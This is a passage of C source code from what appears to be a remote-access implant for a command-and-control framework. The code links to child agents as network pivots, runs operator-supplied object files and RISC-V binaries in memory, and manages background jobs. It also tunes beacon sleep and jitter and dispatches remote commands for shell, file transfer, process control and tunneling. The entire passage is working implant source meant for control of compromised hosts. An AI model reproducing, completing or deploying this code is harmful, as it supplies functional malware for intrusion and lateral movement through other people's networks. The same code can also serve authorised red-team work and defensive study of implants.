        int r = SSL_read(ssl, *out + got, (int)(len - got));
        if (r > 0) { got += r; retries = 0; continue; }
        int e = SSL_get_error(ssl, r);
        if ((e == SSL_ERROR_WANT_READ || e == SSL_ERROR_WANT_WRITE) && ++retries < 100) { usleep(1000); continue; }
        free(*out); *out = NULL; return -1;
    }
    *out_len = len;
    return 0;
}

/* Called only during agent shutdown — g_link_ssl_ctx is never recreated.
 * pthread_once guarantees init runs once; cleanup is final. */
void nax_link_tls_cleanup(void) {
    if (g_link_ssl_ctx) { SSL_CTX_free(g_link_ssl_ctx); g_link_ssl_ctx = NULL; }
}

static int cmd_link_lp_recv(int sock, uint8_t **out, uint32_t *out_len) {
    uint8_t hdr[4];
    ssize_t got = 0;
    while (got < 4) {
        ssize_t r = recv(sock, hdr+got, 4-got, 0);
        if (r <= 0) return -1;
        got += r;
    }
    uint32_t len = (uint32_t)hdr[0] | ((uint32_t)hdr[1]<<8) |
                   ((uint32_t)hdr[2]<<16) | ((uint32_t)hdr[3]<<24);
    if (!len || len > 4*1024*1024) return -1;
    *out = malloc(len);
    if (!*out) return -1;
    got = 0;
    while ((uint32_t)got < len) {
        ssize_t r = recv(sock, *out+got, len-got, 0);
        if (r <= 0) { free(*out); *out=NULL; return -1; }
        got += r;
    }
    *out_len = len;
    return 0;
}

/* ===== cmd_link (0x38) ================================================
 * Connect to a child Linux bind agent and register it as a pivot.
 *
 * args layout: link_type(1)=2 | port(2LE) | ip_len(4LE) | ip_bytes
 *
 * Result layout sent back to server (Go ProcessData reads this):
 *   link_type(1) | watermark(4LE) | beat(sessionId(16)+encrypted_register)
 *
 * The server's ProcessData calls TsListenerInternalHandler(wm, beat)
 * which creates the child agent and returns its ID, then TsPivotCreate
 * links parent↔child in the graph.
 * ====================================================================== */
static uint8_t cmd_link(NaxAgent *a, NaxTask *t,
                         uint8_t **out, uint32_t *out_len)
{
    if (!t->args || t->args_len < 8) {
        const char *msg = "link: args too short";
        *out = (uint8_t *)strdup(msg); *out_len = strlen(msg);
        return NAX_STATUS_ERR;
    }

    /* wire: [link_type(1)][use_tls(1)][port(2LE)][ip_len(4LE)][ip_bytes] */
    if (t->args_len < 9) {
        const char *msg = "link: args too short";
        *out = (uint8_t *)strdup(msg); *out_len = strlen(msg);
        return NAX_STATUS_ERR;
    }
    uint8_t  link_type = t->args[0];
    if (link_type != 2) {
        const char *msg = "link: only tcp-bind (type=2) supported";
        *out = (uint8_t *)strdup(msg); *out_len = strlen(msg);
        return NAX_STATUS_ERR;
    }
    uint8_t  use_tls = t->args[1];
    uint16_t port    = (uint16_t)t->args[2] | ((uint16_t)t->args[3] << 8);
    uint32_t ip_len  = (uint32_t)t->args[4]       |
                       (uint32_t)t->args[5] << 8   |
                       (uint32_t)t->args[6] << 16  |
                       (uint32_t)t->args[7] << 24;
    if (t->args_len < 8 + ip_len || ip_len == 0 || ip_len > 255) {
        const char *msg = "link: bad ip_len";
        *out = (uint8_t *)strdup(msg); *out_len = strlen(msg);
        return NAX_STATUS_ERR;
    }
    char ip[256];
    memcpy(ip, t->args + 8, ip_len);
    ip[ip_len] = '\0';

    /* Connect to child bind agent */
    char port_str[8];
    snprintf(port_str, sizeof(port_str), "%u", (unsigned)port);
    struct addrinfo hints = {0}, *res = NULL;
    hints.ai_family   = AF_INET;
    hints.ai_socktype = SOCK_STREAM;
    hints.ai_flags = AI_NUMERICHOST;
    if (getaddrinfo(ip, port_str, &hints, &res) != 0) {
        char buf[256];
        snprintf(buf, sizeof(buf), "link: getaddrinfo %s:%u failed", ip, port);
        *out = (uint8_t *)strdup(buf); *out_len = strlen(buf);
        return NAX_STATUS_ERR;
    }
    int csock = socket(res->ai_family, res->ai_socktype, res->ai_protocol);
    if (csock < 0 || connect(csock, res->ai_addr, res->ai_addrlen) < 0) {
        freeaddrinfo(res);
        if (csock >= 0) close(csock);
        char buf[256];
        snprintf(buf, sizeof(buf), "link: connect %s:%u failed: %s", ip, port, strerror(errno));
        *out = (uint8_t *)strdup(buf); *out_len = strlen(buf);
        return NAX_STATUS_ERR;
    }
    freeaddrinfo(res);

    SSL     *child_ssl = NULL;
    uint8_t  *beat     = NULL;
    uint32_t  beat_len = 0;

    if (use_tls) {
        child_ssl = link_tls_connect(csock);
        if (!child_ssl) {
            close(csock);
            const char *msg = "link: TLS handshake with child failed";
            *out = (uint8_t *)strdup(msg); *out_len = strlen(msg);
            return NAX_STATUS_ERR;
        }
        if (link_tls_lp_recv(child_ssl, &beat, &beat_len) < 0 || beat_len < 20) {
            SSL_free(child_ssl);
            close(csock);
            const char *msg = "link: failed to read child beat (tls)";
            *out = (uint8_t *)strdup(msg); *out_len = strlen(msg);
            return NAX_STATUS_ERR;
        }
    } else {

        if (cmd_link_lp_recv(csock, &beat, &beat_len) < 0 || beat_len < 20) {
            close(csock);
            const char *msg = "link: failed to read child beat (raw)";
            *out = (uint8_t *)strdup(msg); *out_len = strlen(msg);
            return NAX_STATUS_ERR;
        }
    }

    /* Child beat layout (v2): [wm(4)][aes_key(16)][sessionId(16)][encrypted_register]
     * Build result for ProcessData/InternalHandler:
     *   [link_type(1)][wm(4)][aes_key(16)][sessionId(16)][encrypted_register]
     * InternalHandler uses aes_key to correctly register the child
     * regardless of which transport the parent uses. */
    if (beat_len < 36) { /* wm(4) + key(16) + sid(16) minimum */
        free(beat);
        if (child_ssl) { SSL_shutdown(child_ssl); SSL_free(child_ssl); }
        close(csock);
        const char *msg = "link: child beat too short";
        *out = (uint8_t *)strdup(msg); *out_len = strlen(msg);
        return NAX_STATUS_ERR;
    }
    uint32_t wm = (uint32_t)beat[0] | ((uint32_t)beat[1]<<8) |
                  ((uint32_t)beat[2]<<16) | ((uint32_t)beat[3]<<24);

    /* result = link_type(1) + wm(4) + beat_without_wm(beat_len-4)
     * beat_without_wm = [aes_key(16)][sessionId(16)][encrypted_register] */
    uint32_t result_len = 1 + beat_len; /* 1 for link_type, rest is full beat */
    uint8_t *result = malloc(result_len);
    if (!result) {
        free(beat);
        if (child_ssl) { SSL_shutdown(child_ssl); SSL_free(child_ssl); }
        close(csock);
        const char *msg = "link: out of memory";
        *out = (uint8_t *)strdup(msg); *out_len = strlen(msg);
        return NAX_STATUS_ERR;
    }
    result[0] = link_type;
    result[1] = (uint8_t)(wm);
    result[2] = (uint8_t)(wm >> 8);
    result[3] = (uint8_t)(wm >> 16);
    result[4] = (uint8_t)(wm >> 24);
    memcpy(result + 5, beat + 4, beat_len - 4); /* aes_key + sessionId + encrypted_register */
    /* Save child's AES key before freeing beat — beat+4 is the 16-byte key */
    uint8_t child_aes[16];
    memcpy(child_aes, beat + 4, 16);
    free(beat);

    pivot_add(a, csock, (void *)child_ssl, t->task_id, child_aes);
    *out     = result;
    *out_len = result_len;
    return NAX_STATUS_OK;
}

/* ===== cmd_unlink (0x39) ===== */
static uint8_t cmd_unlink(NaxAgent *a, NaxTask *t,
                            uint8_t **out, uint32_t *out_len)
{
    if (!t->args || t->args_len < 4) {
        const char *msg = "unlink: pivot_id required";
        *out = (uint8_t *)strdup(msg); *out_len = strlen(msg);
        return NAX_STATUS_ERR;
    }
    uint32_t pivot_id = (uint32_t)t->args[0] | ((uint32_t)t->args[1] << 8) |
                        ((uint32_t)t->args[2] << 16) | ((uint32_t)t->args[3] << 24);
    NaxPivot *p = pivot_find(a, pivot_id);
    if (p) {
        pivot_remove(a, pivot_id);
        /* Result wire format: [pivot_id(4LE)][pivot_type(1)]
         * pivot_type=2 means TCP — matches beacon agent convention.
         * pl_results.go CMD_UNLINK parses this to call TsPivotDelete. */
        uint8_t *res = (uint8_t *)malloc(5);
        if (res) {
            res[0] = (uint8_t)(pivot_id);        res[1] = (uint8_t)(pivot_id >> 8);
            res[2] = (uint8_t)(pivot_id >> 16);  res[3] = (uint8_t)(pivot_id >> 24);
            res[4] = 2; /* TCP pivot type */
            *out = res; *out_len = 5;
        }
    } else {
        const char *msg = "unlink: pivot not found";
        *out = (uint8_t *)strdup(msg); *out_len = (uint32_t)strlen(msg);
    }
    return NAX_STATUS_OK;
}

/* ===== BOF execution ===== */
/* Wire: [bof_size(4LE)][bof_bytes][args_size(4LE)][args]  — entry always "go" */
#include "elf_bof.h"
#include "bof_async.h"
#include "rvvm_nax.h"
#include "rvvm_async.h"

static uint8_t cmd_bof(NaxAgent *a, NaxTask *t, uint8_t **out, uint32_t *out_len)
{
    (void)a;
    if (!t->args || t->args_len < 8) {
        *out = (uint8_t *)strdup("bof: insufficient data");
        *out_len = (uint32_t)strlen((char *)*out);
        return NAX_STATUS_ERR;
    }

    uint8_t *p = t->args;
    uint32_t rem = t->args_len;

    /* Read BOF content */
    if (rem < 4) goto bad;
    uint32_t bof_size = p[0] | (p[1]<<8) | (p[2]<<16) | (p[3]<<24);
    p += 4; rem -= 4;
    if (bof_size > rem) goto bad;
    const uint8_t *bof_data = p;
    p += bof_size; rem -= bof_size;

    /* Read packed args */
    uint32_t bof_args_len = 0;
    const uint8_t *bof_args = NULL;
    if (rem >= 4) {
        bof_args_len = p[0] | (p[1]<<8) | (p[2]<<16) | (p[3]<<24);
        p += 4; rem -= 4;
        if (bof_args_len > 0 && bof_args_len <= rem) {
            bof_args = p;
        } else {
            bof_args_len = 0;
        }
    }

    /* Execute BOF — entry is always "go" */
    char *bof_output = NULL;
    uint32_t bof_output_len = 0;
    int rc = nax_bof_execute(bof_data, bof_size,
                             bof_args, bof_args_len,
                             "go",
                             &bof_output, &bof_output_len);

    if (bof_output && bof_output_len > 0) {
        *out = (uint8_t *)bof_output;
        *out_len = bof_output_len;
    } else {
        *out = (uint8_t *)strdup(rc == 0 ? "(no output)" : "BOF execution failed");
        *out_len = (uint32_t)strlen((char *)*out);
        if (bof_output) free(bof_output);
    }

    return (rc == 0) ? NAX_STATUS_OK : NAX_STATUS_ERR;

bad:
    *out = (uint8_t *)strdup("bof: malformed args");
    *out_len = (uint32_t)strlen((char *)*out);
    return NAX_STATUS_ERR;
}

/* ===== BOF execution (RISC-V VM) ===== */
/* Same wire format as cmd_bof: [bof_size(4LE)][bof_bytes][args_size(4LE)][args]
 * but bof_bytes is a static RV64 musl ELF instead of a relocatable .o */
static uint8_t cmd_bof_rv(NaxAgent *a, NaxTask *t, uint8_t **out, uint32_t *out_len)
{
    (void)a;
    if (!t->args || t->args_len < 8) {
        *out = (uint8_t *)strdup("bof_rv: insufficient data");
        *out_len = (uint32_t)strlen((char *)*out);
        return NAX_STATUS_ERR;
    }

    uint8_t *p = t->args;
    uint32_t rem = t->args_len;

    /* Read RISC-V ELF content */
    if (rem < 4) goto bad;
    uint32_t bof_size = p[0] | (p[1]<<8) | (p[2]<<16) | (p[3]<<24);
    p += 4; rem -= 4;
    if (bof_size > rem) goto bad;
    const uint8_t *bof_data = p;
    p += bof_size; rem -= bof_size;

    /* Read packed args */
    uint32_t bof_args_len = 0;
    const uint8_t *bof_args = NULL;
    if (rem >= 4) {
        bof_args_len = p[0] | (p[1]<<8) | (p[2]<<16) | (p[3]<<24);
        p += 4; rem -= 4;
        if (bof_args_len > 0 && bof_args_len <= rem) {
            bof_args = p;
        } else {
            bof_args_len = 0;
        }
    }

    /* Launch RISC-V VM in background thread — single slot, non-blocking */
    int rc = nax_rvvm_async_start(t->task_id, bof_data, bof_size,
                                  bof_args, bof_args_len);
    if (rc < 0) {
        *out = (uint8_t *)strdup("bof_rv: VM slot busy (max 1 concurrent RV64 BOF)");
        *out_len = (uint32_t)strlen((char *)*out);
        return NAX_STATUS_ERR;
    }

    *out = NULL;
    *out_len = 0;
    return NAX_STATUS_ASYNC;

bad:
    *out = (uint8_t *)strdup("bof_rv: malformed args");
    *out_len = (uint32_t)strlen((char *)*out);
    return NAX_STATUS_ERR;
}

/* ===== profile update (HTTPS only) ===== */
#ifdef NAX_HTTPS_MODE
extern void nax_apply_profile(const uint8_t *data, uint32_t data_len);
extern void nax_profile_set_pending(const uint8_t *data, uint32_t data_len);
#endif

static uint8_t cmd_profile_update(NaxAgent *a, NaxTask *t, uint8_t **out, uint32_t *out_len)
{
#ifdef NAX_HTTPS_MODE
    if (!t->args || t->args_len < 4) {
        *out = (uint8_t *)strdup("profile_update: no profile data");
        *out_len = (uint32_t)strlen((char *)*out);
        return NAX_STATUS_ERR;
    }
    nax_profile_set_pending(t->args, t->args_len);
    a->cfg.profile_burst_until = time(NULL) + 1; /* 1seg en modo rafaga para actualizar el perfil en runtime */
    *out = (uint8_t *)strdup("Profile queued — applying on next heartbeat");
    *out_len = (uint32_t)strlen((char *)*out);
    return NAX_STATUS_OK;
#else
    (void)t;
    *out = (uint8_t *)strdup("profile_update: only available in HTTPS mode");
    *out_len = (uint32_t)strlen((char *)*out);
    return NAX_STATUS_ERR;
#endif
}

/* ===== BOF async ===== */

#define NAX_MAX_ASYNC_JOBS 8
static uint32_t g_job_task_ids[NAX_MAX_ASYNC_JOBS] = {0};

static uint8_t cmd_bof_async(NaxAgent *a, NaxTask *t, uint8_t **out, uint32_t *out_len)
{
    (void)a;
    if (!t->args || t->args_len < 8) {
        *out = (uint8_t *)strdup("bof async: insufficient data");
        *out_len = (uint32_t)strlen((char *)*out);
        return NAX_STATUS_ERR;
    }

    uint8_t *p = t->args;
    uint32_t rem = t->args_len;

    if (rem < 4) goto bad;
    uint32_t bof_size = p[0] | (p[1]<<8) | (p[2]<<16) | (p[3]<<24);
    p += 4; rem -= 4;
    if (bof_size > rem) goto bad;
    const uint8_t *bof_data = p;
    p += bof_size; rem -= bof_size;

    uint32_t bof_args_len = 0;
    const uint8_t *bof_args = NULL;
    if (rem >= 4) {
        bof_args_len = p[0] | (p[1]<<8) | (p[2]<<16) | (p[3]<<24);
        p += 4; rem -= 4;
        if (bof_args_len > 0 && bof_args_len <= rem) bof_args = p;
        else bof_args_len = 0;
    }

    int idx = nax_async_start(t->task_id, bof_data, bof_size, bof_args, bof_args_len);
    if (idx < 0) {
        *out = (uint8_t *)strdup("bof async: all job slots busy (max 8)");
        *out_len = (uint32_t)strlen((char *)*out);
        return NAX_STATUS_ERR;
    }

    if (idx >= 0 && idx < NAX_MAX_ASYNC_JOBS)
        g_job_task_ids[idx] = t->task_id;

    /* Don't send result now — async_drain will send it when the BOF completes */
    *out = NULL;
    *out_len = 0;
    return NAX_STATUS_ASYNC;

bad:
    *out = (uint8_t *)strdup("bof async: malformed args");
    *out_len = (uint32_t)strlen((char *)*out);
    return NAX_STATUS_ERR;
}

static uint8_t cmd_bof_jobs(NaxAgent *a, NaxTask *t, uint8_t **out, uint32_t *out_len)
{
    (void)a; (void)t;
    char buf[1280];
    int n = nax_async_list(buf, sizeof(buf) - 128);

    int rv_busy = nax_rvvm_async_busy();

    /* If RV64 is running, strip the "no active jobs" line from ELF-BOF list */
    if (rv_busy && strstr(buf, "(no active jobs)")) {
        n = 0;
        buf[0] = '\0';
    }

    /* Append RV64 slot only when occupied — aligned with ELF-BOF list */
    if (rv_busy)
        n += snprintf(buf + n, sizeof(buf) - n, "  Job #8  rv64     running\n");

    *out = (uint8_t *)strdup(buf);
    *out_len = (uint32_t)n;
    return NAX_STATUS_OK;
}

static uint8_t cmd_bof_kill(NaxAgent *a, NaxTask *t, uint8_t **out, uint32_t *out_len)
{
    (void)a;
    if (!t->args || t->args_len < 4) {
        *out = (uint8_t *)strdup("jobkill: missing job index");
        *out_len = (uint32_t)strlen((char *)*out);
        return NAX_STATUS_ERR;
    }
    int idx = (int)(t->args[0] | (t->args[1]<<8) | (t->args[2]<<16) | (t->args[3]<<24));

    int kill_ok = 0;

    if (idx == 8) {
        /* RV64 interpreter slot */
        kill_ok = (nax_rvvm_async_kill() == 0);
    } else {
        /* ELF-BOF async slots 0-7 */
        kill_ok = (nax_async_kill(idx) == 0);
    }

    if (kill_ok) {
        uint32_t killed_task_id = 0;
        if (idx == 8) {
            killed_task_id = nax_rvvm_async_task_id();
        } else if (idx >= 0 && idx < NAX_MAX_ASYNC_JOBS) {
            killed_task_id      = g_job_task_ids[idx];
            g_job_task_ids[idx] = 0;
        }
        const char *kind = (idx == 8) ? "RV64" : "Async";
        char msg[64]; snprintf(msg, sizeof(msg), "%s job #%d killed", kind, idx);
        uint32_t msglen = (uint32_t)strlen(msg);
        /* Response layout: [task_id(4 LE)][text message] */
        uint8_t *resp = (uint8_t *)malloc(4 + msglen);
        if (!resp) {
            *out = (uint8_t *)strdup(msg); *out_len = msglen;
            return NAX_STATUS_OK;
        }
        resp[0] = (uint8_t)(killed_task_id);
        resp[1] = (uint8_t)(killed_task_id >> 8);
        resp[2] = (uint8_t)(killed_task_id >> 16);
        resp[3] = (uint8_t)(killed_task_id >> 24);
        memcpy(resp + 4, msg, msglen);
        *out = resp; *out_len = 4 + msglen;
        return NAX_STATUS_OK;
    } else {
        *out = (uint8_t *)strdup("jobkill: invalid job index or not running");
        *out_len = (uint32_t)strlen((char *)*out);
        return NAX_STATUS_ERR;
    }
}

/* ===== dispatcher ===== */
uint8_t nax_cmd_sleep(NaxAgent *a, NaxTask *t, uint8_t **out, uint32_t *out_len);

/* Returns a human-readable name for a command ID — used by DBG output. */
const char *nax_cmd_name(uint8_t cmd_id)
{
    switch (cmd_id) {
    case NAX_CMD_WHOAMI:             return "whoami";
    case NAX_CMD_PWD:                return "pwd";
    case NAX_CMD_CD:                 return "cd";
    case NAX_CMD_LS:                 return "ls";
    case NAX_CMD_MKDIR:              return "mkdir";
    case NAX_CMD_RMDIR:              return "rmdir";
    case NAX_CMD_RM:                 return "rm";
    case NAX_CMD_CAT:                return "cat";
    case NAX_CMD_SHELL:              return "shell";
    case NAX_CMD_PS_LIST:            return "ps_list";
    case NAX_CMD_PS_KILL:            return "ps_kill";
    case NAX_CMD_PS_RUN:             return "ps_run";
    case NAX_CMD_IFCONFIG:           return "ifconfig";
    case NAX_CMD_UPLOAD:             return "upload";
    case NAX_CMD_DOWNLOAD:           return "download";
    case NAX_CMD_ENV:                return "env";
    case NAX_CMD_EXIT_THREAD:        return "exit_thread";
    case NAX_CMD_EXIT_PROCESS:       return "exit_process";
    case NAX_CMD_ZIP:                return "zip";
    case NAX_CMD_SLEEP:              return "sleep";
    case NAX_CMD_DOWNLOAD_CANCEL:   return "download_cancel";
    case NAX_CMD_LINK:               return "link";
    case NAX_CMD_UNLINK:             return "unlink";
    case NAX_CMD_BOF:                return "bof";
    case NAX_CMD_BOF_ASYNC:          return "bof_async";
    case NAX_CMD_BOF_JOBS:           return "bof_jobs";
    case NAX_CMD_BOF_KILL:           return "bof_kill";
    case NAX_CMD_BOF_RV:             return "bof_rv";
    case NAX_CMD_PROFILE_UPDATE:     return "profile_update";
    case NAX_CMD_TUNNEL_CONNECT_TCP: return "tunnel_connect_tcp";
    case NAX_CMD_TUNNEL_WRITE_TCP:   return "tunnel_write_tcp";
    case NAX_CMD_TUNNEL_CLOSE:       return "tunnel_close";
    case NAX_CMD_TUNNEL_REVERSE:     return "tunnel_reverse";
    case NAX_CMD_TUNNEL_PAUSE:       return "tunnel_pause";
    case NAX_CMD_TUNNEL_RESUME:      return "tunnel_resume";
    case 0x37:                       return "pivot_exec";
    default:                         return "unknown";
    }
}

uint8_t nax_dispatch(NaxAgent *a, NaxTask *t,
                     uint8_t **out, uint32_t *out_len)
{
    *out     = NULL;
    *out_len = 0;

    DBG_SEC("DISPATCH");
    DBG("cmd=0x%02x (%s) task_id=%u args_len=%u",
        t->cmd_id, nax_cmd_name(t->cmd_id), t->task_id, t->args_len);

    switch (t->cmd_id) {
    case NAX_CMD_WHOAMI:       return cmd_whoami(a, t, out, out_len);
    case NAX_CMD_PWD:          return cmd_pwd(a, t, out, out_len);
    case NAX_CMD_CD:           return cmd_cd(a, t, out, out_len);
    case NAX_CMD_LS:           return cmd_ls(a, t, out, out_len);
    case NAX_CMD_MKDIR:        return cmd_mkdir(a, t, out, out_len);
    case NAX_CMD_RMDIR:        return cmd_rmdir(a, t, out, out_len);
    case NAX_CMD_RM:           return cmd_rm(a, t, out, out_len);
    case NAX_CMD_CAT:          return cmd_cat(a, t, out, out_len);
    case NAX_CMD_SHELL:        return cmd_shell(a, t, out, out_len);
    case NAX_CMD_PS_LIST:      return cmd_ps(a, t, out, out_len);
    case NAX_CMD_IFCONFIG:     return cmd_ifconfig(a, t, out, out_len);
    case NAX_CMD_PS_KILL:      return cmd_ps_kill(a, t, out, out_len);
    case NAX_CMD_PS_RUN:       return cmd_ps_run(a, t, out, out_len);
    case NAX_CMD_UPLOAD:       return cmd_upload(a, t, out, out_len);
    case NAX_CMD_DOWNLOAD:     return cmd_download(a, t, out, out_len);
    case NAX_CMD_ENV:          return cmd_env(a, t, out, out_len);
    case NAX_CMD_EXIT_THREAD:
    case NAX_CMD_EXIT_PROCESS: return cmd_exit(a, t, out, out_len);

    /* 0x37 — relay packed data to a child pivot agent */
    case 0x37:                 return cmd_pivot_exec(a, t, out, out_len);
    case NAX_CMD_ZIP:               return nax_cmd_zip(a, t, out, out_len);
    case NAX_CMD_SLEEP:             return nax_cmd_sleep(a, t, out, out_len);
    case NAX_CMD_DOWNLOAD_CANCEL:  return cmd_download_cancel(a, t, out, out_len);
    case NAX_CMD_LINK:              return cmd_link(a, t, out, out_len);
    case NAX_CMD_UNLINK:            return cmd_unlink(a, t, out, out_len);
    case NAX_CMD_BOF:               return cmd_bof(a, t, out, out_len);
    case NAX_CMD_PROFILE_UPDATE:  return cmd_profile_update(a, t, out, out_len);
    case NAX_CMD_BOF_ASYNC:         return cmd_bof_async(a, t, out, out_len);
    case NAX_CMD_BOF_JOBS:          return cmd_bof_jobs(a, t, out, out_len);
    case NAX_CMD_BOF_KILL:          return cmd_bof_kill(a, t, out, out_len);
    case NAX_CMD_BOF_RV:            return cmd_bof_rv(a, t, out, out_len);

    /* Tunnel commands (implemented in tunnel.c) */
    case NAX_CMD_TUNNEL_CONNECT_TCP: return nax_cmd_tunnel_connect_tcp(a, t, out, out_len);
    case NAX_CMD_TUNNEL_WRITE_TCP:   return nax_cmd_tunnel_write_tcp(a, t, out, out_len);
    case NAX_CMD_TUNNEL_CLOSE:       return nax_cmd_tunnel_close(a, t, out, out_len);
    case NAX_CMD_TUNNEL_REVERSE:     return nax_cmd_tunnel_reverse(a, t, out, out_len);
    case NAX_CMD_TUNNEL_PAUSE:       return nax_cmd_tunnel_pause(a, t, out, out_len);
    case NAX_CMD_TUNNEL_RESUME:      return nax_cmd_tunnel_resume(a, t, out, out_len);

    default: {
        char buf[64];
        snprintf(buf, sizeof(buf), "unknown command: 0x%02x", t->cmd_id);
        *out = (uint8_t *)strdup(buf);
        *out_len = strlen(buf);
        return NAX_STATUS_ERR;
    }
    }
}

/* ===== sleep — set sleep interval (HTTPS and TCP connect-out) ===== */
/* Args: [sleep_ms(4 LE)][jitter_pct(1)]  — 5 bytes
 * Result: [sleep_ms(4 LE)][jitter_pct(1)]["sleep=Xs jitter=Y%"] */
uint8_t nax_cmd_sleep(NaxAgent *a, NaxTask *t, uint8_t **out, uint32_t *out_len)
{
#ifdef NAX_TCP_MODE_BIND
    /* Bind/pivot agents are event-driven by parent — sleep not applicable */
    (void)a; (void)t;
    const char *msg = "sleep: only available in HTTPS and TCP connect-out mode";
    *out = (uint8_t *)strdup(msg);
    *out_len = (uint32_t)strlen(msg);
    return NAX_STATUS_ERR;
#else
    if (!t->args || t->args_len < 5) {
#ifdef NAX_DEBUG
        const char *msg = "sleep: need sleep_ms(4) + jitter(1)";
#else
        const char *msg = "";
#endif
        *out = (uint8_t *)malloc(strlen(msg) + 1);
        if (*out) { memcpy(*out, msg, strlen(msg)); *out_len = strlen(msg); }
        return NAX_STATUS_ERR;
    }
    uint32_t sleep_ms   = (uint32_t)t->args[0] | ((uint32_t)t->args[1] << 8) |
                          ((uint32_t)t->args[2] << 16) | ((uint32_t)t->args[3] << 24);
    uint8_t  jitter_pct = t->args[4] > 100 ? 100 : t->args[4];
    a->cfg.sleep_ms   = sleep_ms;
    a->cfg.jitter_pct = jitter_pct;

    /* Result: binary prefix [sleep_ms(4)][jitter(1)] + text */
    uint8_t buf[128];
    buf[0] = (uint8_t)(sleep_ms & 0xFF);
    buf[1] = (uint8_t)((sleep_ms >> 8) & 0xFF);
    buf[2] = (uint8_t)((sleep_ms >> 16) & 0xFF);
    buf[3] = (uint8_t)((sleep_ms >> 24) & 0xFF);
    buf[4] = jitter_pct;
    uint32_t pos = 5;
    if (sleep_ms == 0 || (sleep_ms % 1000u) == 0)
        pos += (uint32_t)snprintf((char *)buf + pos, sizeof(buf) - pos,
                                  "sleep=%us", sleep_ms / 1000u);
    else
        pos += (uint32_t)snprintf((char *)buf + pos, sizeof(buf) - pos,
                                  "sleep=%ums", sleep_ms);
    if (jitter_pct > 0)
        pos += (uint32_t)snprintf((char *)buf + pos, sizeof(buf) - pos,
                                  " jitter=%u%%", jitter_pct);
    *out = (uint8_t *)malloc(pos);
    if (*out) { memcpy(*out, buf, pos); *out_len = pos; }
    return NAX_STATUS_OK;
#endif
}
